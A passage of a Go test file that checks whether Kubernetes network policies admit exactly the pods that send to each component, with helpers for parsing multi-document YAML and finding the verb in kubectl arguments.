			admitted := false
			for _, sel := range from {
				admitted = admitted || selectsAll(sel, sender)
			}
			if !admitted {
				t.Errorf("el-%s's policy does not admit %v, which posts to it", c.el, sender)
			}
		}
		if len(from) != len(c.senders) {
			t.Errorf("el-%s admits %d kinds of pod, want exactly its %d senders: %v", c.el, len(from), len(c.senders), from)
		}
	}
}

func docsOfFile(t *testing.T, path string) []k8sDoc {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var out []k8sDoc
	for _, raw := range strings.Split(string(b), "\n---") {
		var d k8sDoc
		if err := yaml.Unmarshal([]byte(raw), &d); err == nil && d != nil {
			out = append(out, d)
		}
	}
	return out
}

// kubectlVerb is the first argument of a kubectl call that is not a global
// flag (`-n <ns>`, `--namespace <ns>`, `--flag[=value]`).
func kubectlVerb(args []string) string {
	for i := 0; i < len(args); i++ {
		switch a := args[i]; {
		case a == "-n" || a == "--namespace":
			i++
		case strings.HasPrefix(a, "-"):
		default:
			return a
		}
	}
	return ""
}
